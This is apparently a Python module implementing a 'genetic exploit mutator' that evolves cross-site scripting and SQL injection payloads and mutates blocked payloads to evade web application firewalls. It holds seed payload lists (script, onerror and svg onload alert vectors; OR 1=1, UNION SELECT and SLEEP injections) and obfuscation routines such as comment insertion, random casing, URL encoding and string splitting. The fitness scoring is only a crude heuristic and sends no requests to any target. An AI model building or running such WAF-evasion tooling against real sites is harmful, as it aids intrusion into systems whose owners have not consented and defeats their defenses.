import random
import string
import re
from typing import Dict, List, Any, Tuple
from urllib.parse import quote


class GeneticMutator:
    """Genetic Exploit Mutator — evolves payloads using genetic algorithms.
    
    Like biological evolution:
    1. Population of payloads
    2. Fitness = does it bypass WAF + trigger vulnerability?
    3. Selection = keep the best
    4. Crossover = combine successful payloads
    5. Mutation = random changes
    6. Repeat until optimal payload found
    """

    def __init__(self, population_size=50):
        self.population_size = population_size
        self.generation = 0
        self.best_fitness = 0
        self.best_payload = ""

    def evolve_xss(self, target_url: str, num_generations: int = 20) -> List[Dict]:
        """Evolve XSS payloads for a specific target."""
        # Initialize population
        population = self._init_xss_population()
        
        results = []
        
        for gen in range(num_generations):
            self.generation = gen
            
            # Evaluate fitness
            fitness_scores = []
            for payload in population:
                fitness = self._evaluate_fitness(payload, 'xss')
                fitness_scores.append(fitness)
            
            # Track best
            best_idx = max(range(len(fitness_scores)), key=lambda i: fitness_scores[i])
            if fitness_scores[best_idx] > self.best_fitness:
                self.best_fitness = fitness_scores[best_idx]
                self.best_payload = population[best_idx]
            
            # Selection (tournament)
            selected = self._tournament_select(population, fitness_scores)
            
            # Crossover
            offspring = self._crossover(selected)
            
            # Mutation
            mutated = self._mutate_population(offspring, 'xss')
            
            # Elitism (keep best)
            population = [self.best_payload] + mutated[:self.population_size - 1]
            
            results.append({
                'generation': gen,
                'best_payload': self.best_payload,
                'best_fitness': self.best_fitness,
                'population_diversity': len(set(population)),
            })
        
        # Return evolved payloads
        return [{
            'payload': self.best_payload,
            'type': 'genetic_xss',
            'fitness': self.best_fitness,
            'generations': num_generations,
            'source': 'genetic_mutator',
        }]

    def evolve_sqli(self, num_generations: int = 20) -> List[Dict]:
        """Evolve SQLi payloads."""
        population = self._init_sqli_population()
        
        for gen in range(num_generations):
            fitness_scores = [self._evaluate_fitness(p, 'sqli') for p in population]
            selected = self._tournament_select(population, fitness_scores)
            offspring = self._crossover(selected)
            population = self._mutate_population(offspring, 'sqli')
            self.generation = gen
        
        return [{'payload': p, 'type': 'genetic_sqli', 'source': 'genetic_mutator'} for p in population[:10]]

    def evolve_waf_bypass(self, blocked_payload: str, vuln_type: str, num_generations: int = 30) -> List[Dict]:
        """Evolve a blocked payload to bypass WAF."""
        population = [self._mutate_string(blocked_payload) for _ in range(self.population_size)]
        
        for gen in range(num_generations):
            fitness_scores = []
            for payload in population:
                # Fitness = likely to bypass WAF + still trigger vuln
                bypass_score = self._estimate_waf_bypass(payload, blocked_payload)
                trigger_score = self._estimate_trigger_score(payload, vuln_type)
                fitness = bypass_score * 0.6 + trigger_score * 0.4
                fitness_scores.append(fitness)
            
            selected = self._tournament_select(population, fitness_scores)
            offspring = self._crossover(selected)
            population = self._mutate_population(offspring, vuln_type)
        
        return [{'payload': p, 'type': f'genetic_waf_bypass_{vuln_type}', 'source': 'genetic_mutator'} for p in population[:10]]

    def _init_xss_population(self) -> List[str]:
        """Initialize XSS payload population."""
        templates = [
            '<script>alert(1)</script>',
            '<img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '"><script>alert(1)</script>',
            "'-alert(1)-'",
            '<details open ontoggle=alert(1)>',
            '<iframe src=javascript:alert(1)>',
            '<body onload=alert(1)>',
        ]
        return [random.choice(templates) for _ in range(self.population_size)]

    def _init_sqli_population(self) -> List[str]:
        """Initialize SQLi payload population."""
        templates = [
            "' OR '1'='1",
            "' UNION SELECT NULL--",
            "' AND SLEEP(5)--",
            "1' ORDER BY 1--",
            "admin'--",
            "' OR 1=1 LIMIT 1--",
        ]
        return [random.choice(templates) for _ in range(self.population_size)]

    def _evaluate_fitness(self, payload: str, vuln_type: str) -> float:
        """Evaluate payload fitness (higher = better)."""
        score = 0.0
        
        if vuln_type == 'xss':
            # Higher score for more sophisticated XSS
            if '<script>' in payload: score += 0.3
            if 'alert(' in payload: score += 0.2
            if any(e in payload for e in ['onerror', 'onload', 'onclick']): score += 0.3
            if len(payload) < 50: score += 0.1  # Shorter = harder to detect
            if 'alert' not in payload.lower(): score += 0.1  # Obfuscated
        
        elif vuln_type == 'sqli':
            if "OR" in payload.upper(): score += 0.3
            if "UNION" in payload.upper(): score += 0.4
            if "SLEEP" in payload.upper(): score += 0.3
            if '/**/' in payload: score += 0.2  # Comment bypass
            if '--' in payload: score += 0.1
        
        return min(score, 1.0)

    def _tournament_select(self, population: List[str], fitness: List[float]) -> List[str]:
        """Tournament selection."""
        selected = []
        for _ in range(len(population)):
            i, j = random.sample(range(len(population)), 2)
            if fitness[i] > fitness[j]:
                selected.append(population[i])
            else:
                selected.append(population[j])
        return selected

    def _crossover(self, population: List[str]) -> List[str]:
        """Single-point crossover."""
        offspring = []
        for i in range(0, len(population) - 1, 2):
            p1, p2 = population[i], population[i + 1]
            if len(p1) > 2 and len(p2) > 2:
                point = random.randint(1, min(len(p1), len(p2)) - 1)
                child1 = p1[:point] + p2[point:]
                child2 = p2[:point] + p1[point:]
                offspring.extend([child1, child2])
            else:
                offspring.extend([p1, p2])
        return offspring

    def _mutate_population(self, population: List[str], vuln_type: str) -> List[str]:
        """Apply mutations to population."""
        return [self._mutate_payload(p, vuln_type) if random.random() < 0.3 else p for p in population]

    def _mutate_payload(self, payload: str, vuln_type: str) -> str:
        """Apply single mutation to payload."""
        mutations = [
            self._insert_comment,
            self._case_mutate,
            self._encode_mutate,
            self._split_mutate,
            self._char_swap,
        ]
        mutation = random.choice(mutations)
        return mutation(payload)

    def _mutate_string(self, s: str) -> str:
        """Random string mutation."""
        mutations = [
            lambda s: s.upper(),
            lambda s: s.lower(),
            lambda s: s.replace('<', '%3C'),
            lambda s: s + '<!-- -->',
            lambda s: s.replace(' ', '/**/'),
        ]
        return random.choice(mutations)(s)

    def _insert_comment(self, payload: str) -> str:
        pos = random.randint(0, len(payload))
        return payload[:pos] + '/**/' + payload[pos:]

    def _case_mutate(self, payload: str) -> str:
        return ''.join(c.upper() if random.random() > 0.5 else c.lower() for c in payload)

    def _encode_mutate(self, payload: str) -> str:
        return quote(payload)

    def _split_mutate(self, payload: str) -> str:
        if len(payload) > 4:
            mid = len(payload) // 2
            return payload[:mid] + "'+'" + payload[mid:]
        return payload

    def _char_swap(self, payload: str) -> str:
        if len(payload) > 2:
            i, j = random.sample(range(len(payload)), 2)
            lst = list(payload)
            lst[i], lst[j] = lst[j], lst[i]
            return ''.join(lst)
        return payload

    def _estimate_waf_bypass(self, payload: str, original: str) -> float:
        """Estimate likelihood of bypassing WAF."""
        score = 0.5
        if '/**/' in payload: score += 0.1
        if '%' in payload: score += 0.1
        if len(payload) < len(original): score += 0.1
        if payload != original: score += 0.1
        return min(score, 1.0)

    def _estimate_trigger_score(self, payload: str, vuln_type: str) -> float:
        """Estimate likelihood of triggering vulnerability."""
        if vuln_type == 'xss':
            return 0.8 if 'alert' in payload.lower() or 'onerror' in payload.lower() else 0.3
        elif vuln_type == 'sqli':
            return 0.8 if any(k in payload.upper() for k in ['OR', 'UNION', 'SLEEP']) else 0.3
        return 0.5

    def get_stats(self) -> Dict:
        return {
            'population_size': self.population_size,
            'generation': self.generation,
            'best_fitness': self.best_fitness,
        }
